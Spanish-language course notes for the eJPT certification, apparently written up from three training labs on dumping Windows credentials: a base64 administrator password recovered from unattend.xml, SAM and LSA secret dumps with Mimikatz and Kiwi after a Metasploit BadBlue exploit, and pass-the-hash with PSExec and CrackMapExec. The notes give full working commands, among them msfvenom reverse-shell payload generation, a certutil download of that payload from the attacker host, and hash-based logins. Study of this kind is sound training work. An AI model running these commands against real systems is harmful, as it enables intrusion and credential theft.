---
title: "Volcado de credenciales en Windows (Credentials Dumping)"
aliases:
  - "Credentials Dumping"
  - "Unattended Files, Mimikatz y Pass-the-Hash"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 Volcado de credenciales (Credentials Dumping)

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques a sistemas](../../1-system-attack.md) / [Windows Attacks](../windows-attacks.md) / **Volcado de credenciales**

## Lab 1 - Archivos de instalación desatendida (Unattended Files)

> [!example] 🔬 [Unattended Installation](https://attackdefense.com/challengedetails?cid=2106)
> - IP objetivo: `10.4.19.9`
> - Búsqueda de contraseñas en archivos de configuración de Windows
> - Se proporcionan tanto la máquina Kali como la máquina Windows atacante/víctima

- En la máquina atacante, comprueba el usuario actual:

![](assets/image-20230317213909012.png)

### Explotación

- Desde la máquina Kali, genera un *payload* de `meterpreter` para arquitectura x64:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.4.2 LPORT=1234 -f exe > payload.exe
```

- Levanta un servidor web para alojar el *payload*:

```bash
python -m SimpleHTTPServer 80
```

- Descarga el archivo del *payload* en el sistema objetivo usando la herramienta `certutil` desde `cmd`:

```bash
cd Desktop
certutil -urlcache -f http://10.10.4.2/payload.exe payload.exe
```

- Detén el servidor HTTP e inicia `msfconsole` en la máquina Kali:

```bash
msfconsole -q
```

```bash
use multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LPORT 1234
set LHOST 10.10.4.2
run
```

- Ejecuta `payload.exe` en el sistema objetivo Windows y comprueba la *reverse shell* en Kali:

![](assets/image-20230317215026735.png)

- Busca manualmente el archivo **`unattend.xml`**, que debería encontrarse dentro de:
  - `C:\\Windows\\Panther`

```bash
cd C:\\Windows\\Panther
dir
download unattend.xml
```

![](assets/image-20230317215347887.png)

- En una nueva pestaña de terminal:

```bash
cat unattend.xml
```

![](assets/image-20230317215729174.png)

### Obtención de acceso

- La contraseña en Base64 configurada para el usuario `administrator` es **`QWRtaW5AMTIz`**:
  - Guárdala en un archivo nuevo
  - Decodifícala usando la herramienta `base64`

```bash
nano password.txt
# paste the password, save and exit the file

base64 -d password.txt 
	Admin@123root
```

![](assets/image-20230317220002907.png)

- Prueba las credenciales `administrator`:`Admin@123root` con la herramienta `psexec`:

```
psexec.py administrator@10.4.19.9
```

![](assets/image-20230317220734394.png)

```bash
cd C:\Users\Administrator\Desktop
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `097ab83639dce0ab3429cb0349493f60`
>
> ![](assets/image-20230317221229330.png)

---

## Lab 2 - Mimikatz

> [!example] 🔬 [Windows: Meterpreter: Kiwi Extension](https://attackdefense.com/challengedetails?cid=2340)
> - IP objetivo: `10.2.29.32`
> - Volcado de hashes de contraseñas con **mimikatz**
> - Se proporcionan tanto la máquina Kali como la máquina Windows atacante/víctima

### Enumeración y explotación

```bash
nmap 10.2.29.32
```

```bash
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
```

```bash
nmap -sV -p 80 10.2.29.32
```

```bash
80/tcp open  http    BadBlue httpd 2.7
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

- 📌 Explota **BadBlue 2.7** con `metasploit`:

```bash
msfconsole -q
```

```bash
search badblue
use exploit/windows/http/badblue_passthru
set RHOSTS 10.2.29.32
run
```

### Escalada de privilegios

```bash
sysinfo
getuid
pgrep lsass
migrate 768
```

![NT AUTHORITY\SYSTEM](assets/image-20230318102806294.png)

### Volcado de hashes - Kiwi

- En la sesión de `meterpreter`, carga **Kiwi**:

```bash
load kiwi
help
```

![Kiwi](assets/image-20230318103013814.png)

![Comandos de Kiwi](assets/image-20230318103029174.png)

- Recupera todas las credenciales:

```bash
creds_all
```

```bash
msv credentials
===============
Username       Domain         NTLM                              SHA1
--------       ------         ----                              ----
Administrator  ATTACKDEFENSE  e3c61a68f1b89ee6c8ba9507378dc88d  fa62275e30d286c09d30d8fece82664eb34323ef

wdigest credentials
===================
Username        Domain         Password
--------        ------         --------
(null)          (null)         (null)
ATTACKDEFENSE$  WORKGROUP      (null)
Administrator   ATTACKDEFENSE  (null)
# clear-text passwords are not stored on Win2016

kerberos credentials
====================
Username        Domain         Password
--------        ------         --------
(null)          (null)         (null)
Administrator   ATTACKDEFENSE  (null)
attackdefense$  WORKGROUP      (null)
```

- Vuelca la base SAM mediante LSA (hashes NTLM de todos los usuarios):

```bash
lsa_dump_sam
```

```bash
[+] Running as SYSTEM
[*] Dumping SAM
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460

SAMKey : 858f5bda5c99e45094a6a1387241a33d

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
  Hash NTLM: 58f8e0214224aebc2c5f82fb7cb47ca1

RID  : 000003f0 (1008)
User : student
  Hash NTLM: bd4ca1fbe028f3c5066467a7f6a73b0b
```

![](assets/image-20230318103558773.png)

- Vuelca los secretos de LSA (*LSA secrets*). Esto puede revelar contraseñas en texto plano:

```
lsa_dump_secrets
```

```bash
[+] Running as SYSTEM
[*] Dumping LSA secrets
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326

Local name : ATTACKDEFENSE ( S-1-5-21-3688751335-3073641799-161370460 )
Domain name : WORKGROUP

Policy subsystem is : 1.18
LSA Key(s) : 1, default {47980b9c-8bd1-89c9-bfb5-0c4fca25e625}
  [00] {47980b9c-8bd1-89c9-bfb5-0c4fca25e625} 247e7be223db5e50291fc0fcec276ff8236c32a8a6183c5a0d0b6b044590ce06

Secret  : DPAPI_SYSTEM
cur/hex : 01 00 00 00 34 5e 65 80 f9 04 a4 8c a5 0e 6c 74 6c d2 c3 b8 8e 7a ca c3 a3 3b 0e 6e 0a 64 f3 12 fc c7 92 67 a3 2f d5 d1 e4 41 33 ac 
    full: 345e6580f904a48ca50e6c746cd2c3b88e7acac3a33b0e6e0a64f312fcc79267a32fd5d1e44133ac
    m/u : 345e6580f904a48ca50e6c746cd2c3b88e7acac3 / a33b0e6e0a64f312fcc79267a32fd5d1e44133ac
old/hex : 01 00 00 00 c1 3a 28 e3 94 7b 64 5d 94 29 b4 c9 1c 9b 0c b1 b6 5a aa 2c 34 4d ee ed 86 74 0f 12 25 37 8c 38 69 b3 b4 53 b6 37 86 44 
    full: c13a28e3947b645d9429b4c91c9b0cb1b65aaa2c344deeed86740f1225378c3869b3b453b6378644
    m/u : c13a28e3947b645d9429b4c91c9b0cb1b65aaa2c / 344deeed86740f1225378c3869b3b453b6378644

Secret  : NL$KM
cur/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66 d4 3b 95 80 92 7d 67 78 b7 1d f9 2d a5 55 b7 a3 61 aa 4d 86 95 85 43 86 e3 12 9e c4 91 cf 9a 5b d8 bb 0d ae fa d3 41 e0 d8 66 3d 19 75 a2 d1 b2 
old/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66 d4 3b 95 80 92 7d 67 78 b7 1d f9 2d a5 55 b7 a3 61 aa 4d 86 95 85 43 86 e3 12 9e c4 91 cf 9a 5b d8 bb 0d ae fa d3 41 e0 d8 66 3d 19 75 a2 d1 b2
```

### Volcado de hashes - Mimikatz.exe

```bash
cd C:\\
mkdir Temp
cd Temp
meterpreter > upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
shell
```

- Ejecuta `mimikatz.exe`:

```bash
mimikatz.exe
privilege::debug
	Privilege '20' OK
# I have the required privileges for hash extraction from memory
```

- Vuelca la caché del proceso `lsass`:

```bash
lsadump::sam
```

![lsadump::sam](assets/image-20230318104523998.png)

```bash
lsadump::secrets
```

![lsadump::secrets](assets/image-20230318104555711.png)

- Muestra las contraseñas de inicio de sesión cuando se almacenan en texto plano:
  - En este caso, el almacenamiento de contraseñas en texto plano está deshabilitado (`(null)`)

```
sekurlsa::logonPasswords
```

![sekurlsa::logonPasswords](assets/image-20230318104804752.png)

> [!success]- Revelar Flag — El hash NTLM de `Administrator` es: 🚩
> `e3c61a68f1b89ee6c8ba9507378dc88d`

> [!success]- Revelar Flag — El hash NTLM de `student` es: 🚩
> `bd4ca1fbe028f3c5066467a7f6a73b0b`

> [!success]- Revelar Flag — La `SysKey` es: 🚩
> `377af0de68bdc918d22c57a263d38326`

---

## Lab 3 - Pass-the-Hash

> [!example] 🔬 [Windows: Meterpreter: Kiwi Extension](https://attackdefense.com/challengedetails?cid=2340) — mismo laboratorio que el Lab 2
> - IP objetivo actualizada: `10.2.29.32`
> - Uso del ataque **Pass-the-Hash**
> - Se proporcionan tanto la máquina Kali como la máquina Windows atacante/víctima

### Enumeración y explotación

```bash
nmap 10.2.23.202
```

```bash
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5357/tcp open  wsdapi
```

```bash
nmap -sV -p 80 10.2.23.202
```

```bash
80/tcp open  http    BadBlue httpd 2.7
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

- 📌 Explota **BadBlue 2.7** con `metasploit`:

```bash
msfconsole -q
```

```bash
search badblue
use exploit/windows/http/badblue_passthru
set RHOSTS 10.2.23.202
run
```

### Escalada de privilegios

```bash
pgrep lsass
migrate 772
getuid
	Server username: NT AUTHORITY\SYSTEM
```

### Volcado de hashes - Kiwi

```bash
load kiwi
```

```bash
lsa_dump_sam
```

```bash
[+] Running as SYSTEM
[*] Dumping SAM
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460

SAMKey : 858f5bda5c99e45094a6a1387241a33d

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
  Hash NTLM: 58f8e0214224aebc2c5f82fb7cb47ca1

RID  : 000003f0 (1008)
User : student
  Hash NTLM: bd4ca1fbe028f3c5066467a7f6a73b0b
```

> [!note] 📌 Guarda los hashes NTLM de los usuarios en un archivo de texto para uso futuro
> `Administrator: e3c61a68f1b89ee6c8ba9507378dc88d`
>
> `student: bd4ca1fbe028f3c5066467a7f6a73b0b`

### Pass-the-Hash con PSExec

```bash
hashdump
```

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
student:1008:aad3b435b51404eeaad3b435b51404ee:bd4ca1fbe028f3c5066467a7f6a73b0b:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
```

- Es necesario el formato LM+NTLM, así que copia la cadena:

`aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d`

- **Usa PSExec para iniciar sesión con el usuario `Administrator` y sus hashes de contraseña:**

```bash
background
search psexec
use exploit/windows/smb/psexec
options
sessions
# change Payload options
set LPORT 4422
set RHOSTS 10.2.23.202
set SMBUser Administrator
set SMBPass aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d
# set target Native\ upload
exploit
```

```bash
getuid
sysinfo
```

![](assets/image-20230318112152450.png)

### CrackMapExec

```bash
crackmapexec smb 10.2.23.202 -u Administrator -H "e3c61a68f1b89ee6c8ba9507378dc88d" -x "whoami"
```

![](assets/image-20230318112609267.png)
